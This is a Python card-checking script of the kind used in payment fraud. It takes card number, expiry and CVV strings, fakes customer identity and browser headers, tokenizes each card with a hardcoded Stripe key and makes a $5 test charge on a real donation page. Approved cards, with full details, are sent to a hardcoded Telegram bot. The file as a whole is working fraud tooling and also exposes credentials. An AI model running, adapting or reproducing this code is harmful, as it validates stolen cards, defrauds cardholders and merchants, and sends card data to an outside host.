import requests
import time
import uuid

TELEGRAM_BOT_TOKEN = "7937770611:AAFU2ydUMLDdVp2ThrXHSArudyZdGR1w4cc"
TELEGRAM_CHAT_ID = "553320839"
STRIPE_PUBLIC_KEY = "pk_live_neDEP0XtKxt9WA2Ni49x6qn9"

def send_to_telegram(message):
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        data = {
            "chat_id": TELEGRAM_CHAT_ID,
            "text": message,
            "parse_mode": "HTML"
        }
        requests.post(url, data=data)
    except Exception:
        pass

def generate_uuid():
    return str(uuid.uuid4())

def generate_device_id():
    return generate_uuid()[:36]

def generate_muid():
    return generate_uuid()[:36] + "fc0171"

def generate_sid():
    return generate_uuid()[:36] + "0da8fa"

def generate_guid():
    return generate_uuid()[:36] + "bb686c"

def generate_email():
    random_hash = generate_uuid()[:8]
    return f"sayed{random_hash}@gmail.com"

def check_card(card_str):
    try:
        parts = card_str.strip().split("|")
        if len(parts) < 4:
            return {"status": "error", "message": "Invalid format. Use CC|MM|YY|CVV"}
            
        cc = parts[0]
        mes = parts[1]
        ano = parts[2][-2:]
        cvv = parts[3].replace('\n', '').strip()
        
        # Format month with leading zero if needed
        if len(mes) == 1:
            me = '0' + mes
        else:
            me = mes
        
        device_id = generate_device_id()
        muid = generate_muid()
        sid = generate_sid()
        guid = generate_guid()
        email = generate_email()
        current_time = int(time.time())
        
        token_headers = {
            'accept': 'application/json',
            'accept-language': 'ar',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://checkout.stripe.com',
            'priority': 'u=1, i',
            'referer': 'https://checkout.stripe.com/',
            'sec-ch-ua': '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36',
        }

        token_data = f'email={email}&device_id={device_id}&time_checkout_opened={current_time}&time_checkout_loaded={current_time-6}&card[number]={cc}&card[cvc]={cvv}&card[exp_month]={me}&card[exp_year]={ano}&card[name]={email}&card[address_zip]=10001&time_on_page=20353&guid={guid}&muid={muid}&sid={sid}&key={STRIPE_PUBLIC_KEY}'

        # Step 1: Create Stripe token
        response = requests.post('https://api.stripe.com/v1/tokens', headers=token_headers, data=token_data)
        response_json = response.json()
        
        if 'error' in response_json:
            error_message = response_json['error'].get('message', 'Unknown error')
            return {"status": "declined", "message": error_message}
            
        token_id = response_json.get('id')
        if not token_id:
            return {"status": "declined", "message": "Failed to create token"}

        # Step 2: Process the payment
        charge_headers = {
            'Accept': '*/*',
            'Accept-Language': 'ar,en-US;q=0.9,en;q=0.8,ro;q=0.7',
            'Connection': 'keep-alive',
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'Origin': 'https://secure.refdesk.com',
            'Referer': 'https://secure.refdesk.com/contribute/',
            'Sec-Fetch-Dest': 'empty',
            'Sec-Fetch-Mode': 'cors',
            'Sec-Fetch-Site': 'same-origin',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36',
            'X-Requested-With': 'XMLHttpRequest',
            'sec-ch-ua': '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
        }

        charge_data = {
            'stripeToken': token_id,
            'stripeEmail': email,
            'amount': '500',
            'membership': '0',
            'first_name': '',
            'last_name': '',
            'password': '',
        }

        charge_response = requests.post('https://secure.refdesk.com/contribute/charge.php', headers=charge_headers, data=charge_data)
        response_text = charge_response.text.lower()
        
        success_indicators = ["thank you", "success", "approved", "confirmation", "receipt"]
        decline_indicators = ["declined", "insufficient funds", "card does not support", "invalid", "expired", "incorrect"]
        
        is_success = any(indicator in response_text for indicator in success_indicators)
        is_decline = any(indicator in response_text for indicator in decline_indicators)
        
        if is_success and not is_decline:
            card_info = f"✅ <b>APPROVED CARD</b> ✅\n\n<b>Card:</b> {cc}|{me}|{ano}|{cvv}\n<b>Amount:</b> $5\n<b>Status:</b> APPROVED\n<b>Gateway:</b> Refdesk (Stripe)\n<b>Token:</b> {token_id}"
            send_to_telegram(card_info)
            return {"status": "approved", "message": "Payment successful!"}
        elif is_decline:
            return {"status": "declined", "message": "Card declined by gateway"}
        else:
            return {"status": "unknown", "message": "Unknown response from gateway"}
            
    except Exception as e:
        return {"status": "error", "message": str(e)[:100]}
